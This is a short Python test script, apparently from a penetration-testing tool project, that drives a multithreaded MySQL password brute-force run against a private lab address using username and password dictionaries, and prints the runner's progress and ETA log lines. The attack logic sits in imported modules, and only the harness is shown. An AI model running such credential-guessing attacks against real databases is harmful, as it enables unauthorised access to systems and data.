#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""Round 6 ETA 日志实测 (慢模式 = 全分片)"""
import io
import logging
import sys

sys.path.insert(0, r"D:\Woniu\DarkHunter")
import brute.tools.mysql_utils  # noqa

from tools.brute_runner import run_brute
from tools.dict_loader import load_lines
from tools.mysql_utils import try_mysql_login
import brute.mysql_brute as mb
from functools import partial

log_buf = io.StringIO()
log_handler = logging.StreamHandler(log_buf)
log_handler.setLevel(logging.INFO)
log_handler.setFormatter(logging.Formatter("%(message)s"))
runner_logger = logging.getLogger("brute.tools.brute_runner")
runner_logger.addHandler(log_handler)
runner_logger.setLevel(logging.INFO)

users = load_lines("sys_name.txt")
passwds = load_lines("passwd.txt")
ordered_users = list(mb.PRIORITY_USERS) + [u for u in users if u not in mb.PRIORITY_USERS]
ordered_passes = list(mb.PRIORITY_PASSES) + [p for p in passwds if p not in mb.PRIORITY_PASSES]

# 全分片模式(慢),跑 162 任务
tasks = [("192.168.88.66", 3306, u, p, 3, 0) for u in ordered_users for p in ordered_passes]
login = partial(try_mysql_login, no_split_handshake=False)
ret = run_brute(try_login=login, tasks=tasks, threads=10, max_errors=100,
                host_port_label="88.66:3306 (全分片)", progress_log_every=20,
                suppress_print=True)

print("=== 全分片进度日志 (慢,看 ETA) ===")
for line in log_buf.getvalue().splitlines():
    if "进度" in line:
        print(f"  {line}")

print(f"\n  elapsed={ret['elapsed']:.2f}s, found={len(ret['found'])}, errors={ret['error_count']}")

runner_logger.removeHandler(log_handler)